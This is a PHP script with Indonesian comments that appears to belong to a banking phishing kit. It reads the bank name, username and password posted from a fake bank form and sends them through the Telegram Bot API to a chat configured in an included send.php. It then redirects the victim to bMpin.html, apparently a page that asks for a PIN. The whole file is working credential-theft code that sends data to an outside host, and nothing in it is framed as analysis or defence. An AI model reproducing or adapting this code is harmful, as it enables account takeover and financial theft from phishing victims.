<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia (sesuaikan jika perlu)
include "./send.php";

// Ambil data dari form Laporan Bank
$nama_bank = isset($_POST['nama_bank']) ? htmlspecialchars($_POST['nama_bank']) : '';
$username = isset($_POST['username']) ? htmlspecialchars($_POST['username']) : '';
$password = isset($_POST['password']) ? htmlspecialchars($_POST['password']) : '';

// Susun pesan dengan format seperti contoh kamu
$message = "
*𝐋𝐚𝐩𝐨𝐫𝐚𝐧 𝐀𝐤𝐮𝐧 𝐁𝐚𝐧𝐤 𝐋𝐚𝐢𝐧*


• 𝐁𝐚𝐧𝐤: $nama_bank
• 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞 : $username 
• 𝐊𝐚𝐭𝐚 𝐒𝐚𝐧𝐝𝐢 : $password
";

// Fungsi untuk mengirim pesan ke Telegram
function sendMessage($telegram_id, $message, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage?parse_mode=markdown&chat_id=" . $telegram_id;
    $url .= "&text=" . urlencode($message);

    $ch = curl_init();
    $optArray = array(
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true
    );
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);

    return $result;
}

// Kirim pesan ke Telegram
sendMessage($telegram_id, $message, $id_bot);

// Setelah terkirim, alihkan ke halaman bMpin.html
header("Location: /bMpin.html");
exit;
?>